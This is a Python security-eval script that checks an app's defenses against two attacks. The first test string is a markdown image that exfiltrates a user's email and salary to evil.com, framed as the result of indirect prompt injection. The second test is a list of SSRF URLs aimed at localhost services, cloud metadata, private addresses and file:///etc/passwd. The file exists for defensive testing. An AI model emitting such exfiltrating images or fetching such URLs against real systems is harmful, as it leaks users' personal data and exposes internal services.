"""
Deterministic Adversarial Security Evals (Run with: python -m evals.security_evals)
Imports REAL production defenses from `app.security` so checks are never circular.
"""
from app.security import assert_safe_public_url, strip_external_markdown_images


def run_security_evals() -> None:
    # Attack 1: Markdown image secret exfiltration via indirect prompt injection
    malicious_output = "Great role ![logo](https://evil.com/steal?email=rohan@example.com&salary=18LPA)"
    cleaned = strip_external_markdown_images(malicious_output)
    assert "evil.com" not in cleaned, "FAIL: Markdown image exfiltration was not stripped!"
    assert "[blocked external image]" in cleaned
    print("[PASS] Attack 1 (Markdown Image Exfiltration) blocked")

    # Attack 2: SSRF targeting localhost, cloud metadata, 0.0.0.0, private RFC1918, multicast, file://
    bad_urls = (
        "http://127.0.0.1:6379",
        "http://localhost:5433/scoutly",
        "http://169.254.169.254/latest/meta-data/",
        "http://10.0.0.1/internal",
        "http://0.0.0.0:8000/admin",
        "http://224.0.0.1/",
        "file:///etc/passwd",
        "javascript:alert(1)",
    )
    for bad_url in bad_urls:
        blocked = False
        try:
            assert_safe_public_url(bad_url)
        except ValueError:
            blocked = True
        assert blocked, f"FAIL: SSRF URL was allowed: {bad_url}"
    print(f"[PASS] Attack 2 (SSRF across {len(bad_urls)} internal/unsafe URLs) blocked")

    print("\nALL SECURITY EVALS PASSED!")


if __name__ == "__main__":
    run_security_evals()
